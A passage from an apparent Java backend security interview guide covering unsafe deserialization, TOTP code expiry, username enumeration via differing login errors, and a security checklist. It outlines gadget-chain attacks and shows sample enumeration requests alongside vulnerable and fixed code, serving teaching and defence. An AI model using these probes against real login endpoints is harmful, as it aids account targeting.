1. Attacker crafts a serialized object using a "gadget chain" (e.g., Apache Commons Collections)
2. During deserialization, the gadget chain triggers arbitrary code execution
3. No authentication needed — just send the malicious bytes

**Mitigations:**

```java
// 1. ObjectInputFilter (Java 9+) — whitelist allowed classes
ObjectInputStream ois = new ObjectInputStream(inputStream);
ois.setObjectInputFilter(filterInfo -> {
    if (filterInfo.serialClass() != null) {
        String className = filterInfo.serialClass().getName();
        if (className.startsWith("com.myapp.model.")) {
            return ObjectInputFilter.Status.ALLOWED;
        }
        return ObjectInputFilter.Status.REJECTED;
    }
    return ObjectInputFilter.Status.UNDECIDED;
});

// 2. Global filter (JVM-wide)
// -Djdk.serialFilter=com.myapp.model.**;!*

// 3. BEST: Don't use Java serialization at all
// Use JSON (Jackson), Protocol Buffers, or other safe formats
```

| Approach | Security |
|----------|----------|
| Java serialization of untrusted data | ❌ Extremely dangerous |
| `ObjectInputFilter` whitelist | ⚠️ Defense-in-depth (still risky) |
| JSON with Jackson (no polymorphic types) | ✅ Safe |
| Jackson with `@JsonTypeInfo` enabled globally | ❌ Dangerous (allows type injection) |
| Protocol Buffers / Avro / Thrift | ✅ Safe (schema-based) |

> **Golden rule:** Never deserialize untrusted data with `ObjectInputStream`. If you must accept serialized Java objects, use an extremely strict whitelist.

---

### Scenario 21: "Two-factor auth codes don't expire."

**Answer:**

**Risk:** A captured, phished, or shoulder-surfed TOTP code is valid forever → 2FA is effectively useless.

**TOTP (Time-based One-Time Password) — RFC 6238:**
- Code changes every **30 seconds**
- Server should accept current window ± 1 (to handle clock drift)
- Each code is valid for **at most 90 seconds**

```java
// Using a TOTP library (e.g., GoogleAuth)
public boolean verifyTOTP(String secret, String userCode) {
    GoogleAuthenticator gAuth = new GoogleAuthenticator(
        new GoogleAuthenticatorConfig.GoogleAuthenticatorConfigBuilder()
            .setTimeStepSizeInMillis(30_000)  // 30-second window
            .setWindowSize(1)                  // Accept current ± 1 window
            .build()
    );
    return gAuth.authorize(secret, Integer.parseInt(userCode));
}
```

**Additional protections:**
- **One-time use:** Track used codes and reject replays within the validity window
- **Backup codes:** Pre-generated, one-time-use, stored hashed
- **Rate limit 2FA attempts:** Max 5 attempts per 15 minutes

**Follow-up trap:** *"If TOTP codes change every 30 seconds, what if the user's phone clock is off?"*
→ That's what `windowSize` handles. With `windowSize=1`, the server accepts codes from the previous, current, and next 30-second window. For highly drifted clocks, the server can track the drift offset per user.

---

### Scenario 22: "Your API returns different error messages for wrong username vs wrong password."

**Answer:**

**Risk — User Enumeration:**

```
POST /login {"username": "admin", "password": "wrong"}
→ 401: "Incorrect password"          ← Attacker now knows "admin" exists

POST /login {"username": "xyz123", "password": "wrong"}
→ 401: "User not found"              ← Attacker knows "xyz123" doesn't exist
```

Attacker can systematically enumerate valid usernames, then focus password attacks on confirmed accounts.

```java
// ❌ LEAKS INFORMATION
if (user == null) {
    throw new AuthException("User not found");           // Username enumeration
}
if (!passwordEncoder.matches(password, user.getHash())) {
    throw new AuthException("Incorrect password");       // Confirms user exists
}

// ✅ FIXED — generic message
public User authenticate(String username, String password) {
    User user = userRepository.findByUsername(username).orElse(null);

    if (user == null || !passwordEncoder.matches(password, user.getPasswordHash())) {
        // Same message regardless of which check failed
        throw new BadCredentialsException("Invalid username or password");
    }

    return user;
}
```

**Also applies to:**
- **Registration:** "This email is already registered" → use "If this email isn't registered, you'll receive a confirmation"
- **Password reset:** "No account with this email" → use "If the email exists, a reset link will be sent"
- **Timing attacks:** Even if the message is the same, the response might be faster when the user doesn't exist (no BCrypt hash comparison). **Fix:** Always perform a dummy BCrypt comparison:

```java
private static final String DUMMY_HASH = new BCryptPasswordEncoder().encode("dummy");

public User authenticate(String username, String password) {
    User user = userRepository.findByUsername(username).orElse(null);

    if (user == null) {
        passwordEncoder.matches(password, DUMMY_HASH); // Constant-time regardless
        throw new BadCredentialsException("Invalid username or password");
    }

    if (!passwordEncoder.matches(password, user.getPasswordHash())) {
        throw new BadCredentialsException("Invalid username or password");
    }

    return user;
}
```

> **The dummy hash comparison** prevents timing-based user enumeration — the response time is consistent whether the user exists or not.

---

## Quick Reference: Security Checklist for Backend APIs

| Category | Must-have |
|----------|-----------|
| **Authentication** | BCrypt/Argon2 passwords, JWT with expiry, refresh token rotation |
| **Authorization** | Deny-by-default, ownership checks (no IDOR), principle of least privilege |
| **Input Validation** | Whitelist approach, `@Valid`, parameterized queries |
| **Encryption** | TLS 1.3, AES-256-GCM for data-at-rest, mTLS for service-to-service |
| **Headers** | HSTS, CSP, X-Content-Type-Options, X-Frame-Options |
| **Secrets** | Vault/Secrets Manager, never in code or config files |
| **Logging** | PII masking, no stack traces to clients, trace IDs |
| **Dependencies** | Regular scanning (Dependabot, OWASP DC), no known CVEs |
| **Rate Limiting** | Per-IP, per-user, stricter on auth endpoints |
| **CORS** | Explicit origin whitelist, no wildcard in production |
